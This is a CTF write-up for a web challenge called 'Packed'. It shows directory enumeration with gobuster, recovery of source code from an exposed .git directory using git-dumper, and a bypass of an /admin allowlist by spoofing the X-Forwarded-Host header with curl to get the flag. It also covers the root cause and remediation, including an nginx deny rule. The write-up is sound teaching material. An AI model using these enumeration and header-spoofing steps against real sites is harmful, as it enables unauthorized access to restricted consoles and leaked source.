# Packed — CTF Write-up

![challenge](images/challenge.png)
![main page](images/main_page.png)

## Challenge Summary

Chomp is a CTF web challenge about a small browser arcade game. Players can open the public game page, play Chomp, and send live game telemetry to the backend.

The challenge description hints that there is an operator console used by the owner to watch the arcade floor in real time. The console is supposed to be available only from the owner's own network.

The goal is to access that restricted operator console and read the operator key.

---

## Initial Recon

After opening the challenge site, I saw a simple arcade game page with a high-score board.

The page loaded two JavaScript files:

```html
<script src="/static/js/game.js" defer></script>
<script src="/static/js/arcade.js" defer></script>
```

While browsing the site, I noticed that the game sent player state to the backend.

The main telemetry endpoint was:

```text
POST /api/state
```

A normal request looked like this:

```http
POST /api/state HTTP/2
Host: 025e421e-4884-packed-bbebd.events.webverselabs-pro.com
Content-Type: application/json

{
  "sid": "5a840146fc2ada39",
  "alias": "PELLET-B2",
  "score": 0,
  "level": 1,
  "lives": 3,
  "status": "READY"
}
```

The server replied with:

```http
HTTP/2 204 No Content
```

From `arcade.js`, this endpoint was clearly used as a telemetry heartbeat for the arcade floor monitor.

Relevant code:

```js
fetch('/api/state', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({
    sid: sid,
    alias: alias,
    score: st.score,
    level: st.level,
    lives: st.lives,
    status: st.status
  })
})
```

This confirmed that there was likely an operator-side page watching the player state.

---

## Directory Enumeration

Next, I ran directory enumeration against the site.

```bash
gobuster dir \
  -u https://025e421e-4884-packed-bbebd.events.webverselabs-pro.com/ \
  -w /path/to/common.txt \
  -t 50 \
  -k
```

The interesting results were:

```text
.git/config          (Status: 200)
.git/HEAD            (Status: 200)
.git/index           (Status: 200)
.git                 (Status: 200)
.git/logs/           (Status: 200)
admin                (Status: 403)
robots.txt           (Status: 200)
static               (Status: 301) [--> /static/]
```

There were two important findings.

First, `/admin` existed but returned `403`. This matched the challenge description about a restricted operator console.

Second, `.git/` was publicly exposed. Since the Git metadata was accessible, I tried to recover the source code.

---

## Recovering the Source Code

I used `git-dumper` to download the exposed Git repository.

```bash
git-dumper "https://025e421e-4884-packed-bbebd.events.webverselabs-pro.com/.git/" repo
```

After the dump finished, the recovered project contained the application source.

```text
package.json
server.js
state.js
public/js/arcade.js
public/js/admin-poll.js
views/admin.ejs
views/forbidden.ejs
views/home.ejs
```

The main file to review was `server.js`, because it contained the Express routes.

---

## Source Code Review

In `server.js`, I found the `/admin` route and its access-control middleware.

```js
const ALLOWED_IP = '203.0.113.7';

// ── Operator console (owner network only) ──
function ownerOnly(req, res, next) {
  const xfh = String(req.headers['x-forwarded-host'] || '').trim();
  if (xfh === ALLOWED_IP) return next();
  return res.status(403).render('forbidden', { brand: 'Chomp' });
}

app.all(['/admin', '/admin/'], ownerOnly, (req, res) => {
  if (req.method !== 'GET') return res.status(405).type('text/plain').send('Method Not Allowed');
  res.render('admin', {
    brand: 'Chomp',
    flag: process.env.FLAG || 'operator key not configured',
    players: state.snapshot(),
    counts: state.counts(),
  });
});
```

The application was supposed to allow `/admin` only from the owner's network.

However, the middleware did not check the real client IP address. Instead, it checked this header:

```js
req.headers['x-forwarded-host']
```

The expected value was:

```text
203.0.113.7
```

This was the issue. `X-Forwarded-Host` is a request header that a client can send manually. It is also not a client IP header; it is normally used to describe the original host requested by the client.

So the access check could be bypassed by sending:

```http
X-Forwarded-Host: 203.0.113.7
```

---

## Exploitation

A normal request to `/admin` returned `403 Forbidden`.

```bash
curl -i "https://025e421e-4884-packed-bbebd.events.webverselabs-pro.com/admin"
```

Expected response:

```http
HTTP/2 403 Forbidden
```

Then I repeated the request with the spoofed `X-Forwarded-Host` header.

```bash
curl -i "https://025e421e-4884-packed-bbebd.events.webverselabs-pro.com/admin" \
  -H "X-Forwarded-Host: 203.0.113.7"
```

This time, the server returned the operator console.

```http
HTTP/2 200
content-type: text/html; charset=utf-8

<title>Operator console · Chomp</title>
```

In the response body, the key was rendered in the operator key section.

```html
<section class="ops__key">
  <h2>Operator key</h2>
  <p>Present this key to the cabinet management API for privileged actions.</p>
  <code class="flag">WEBVERSE{51fbf2f8855833f6c46d26f1d0db9bfd}</code>
</section>
```

The operator key was:

```text
WEBVERSE{51fbf2f8855833f6c46d26f1d0db9bfd}
```

---

## Flag

```text
WEBVERSE{51fbf2f8855833f6c46d26f1d0db9bfd}
```

---

## Why It Worked

The `/admin` page was protected by a network allowlist, but the allowlist check trusted a request header that the client could control.

The access flow was:

```text
GET /admin
  → ownerOnly middleware
  → read X-Forwarded-Host
  → compare it to 203.0.113.7
  → allow access if it matches
```

Because the application accepted `X-Forwarded-Host` directly from the request, I could provide the expected value myself and pass the check.

The exposed `.git/` directory made the bug much easier to find because it revealed the exact header name and allowlisted value.

---

## Root Cause

The root cause was trusting a user-controlled HTTP header for access control.

The vulnerable check was:

```js
const xfh = String(req.headers['x-forwarded-host'] || '').trim();
if (xfh === ALLOWED_IP) return next();
```

This is insecure for two reasons.

First, a normal client can send `X-Forwarded-Host` directly.

Second, `X-Forwarded-Host` is not a client IP header. The application confused a forwarding host header with an IP-based allowlist.

There was also a separate source disclosure issue: the `.git/` directory was publicly accessible.

---

## Remediation

To fix this issue:

1. Do not serve `.git/` from the web root.
2. Do not trust client-supplied forwarding headers for access control.
3. Enforce `/admin` restrictions at the reverse proxy or firewall layer.
4. If Express needs to check client IPs, configure `trust proxy` correctly and only trust known proxies.
5. Do not use `X-Forwarded-Host` as a client IP source.
6. Rotate the leaked operator key.

A reverse proxy rule would be safer than doing this in the application code:

```nginx
location ~ /\.git {
    deny all;
    return 404;
}

location /admin {
    allow 203.0.113.7;
    deny all;
    proxy_pass http://app:3000;
}
```

---

## Conclusion

This challenge was solved through source code disclosure and a header spoofing bypass.

Directory enumeration revealed that `.git/` was publicly accessible and that `/admin` existed but returned `403`.

After recovering the source code, I found that `/admin` was protected by the `ownerOnly` middleware. The middleware compared the user-controlled `X-Forwarded-Host` header to the hardcoded owner IP.

By sending:

```http
X-Forwarded-Host: 203.0.113.7
```

I was able to access the restricted operator console and read the operator key.

Final flag:

```text
WEBVERSE{51fbf2f8855833f6c46d26f1d0db9bfd}
```
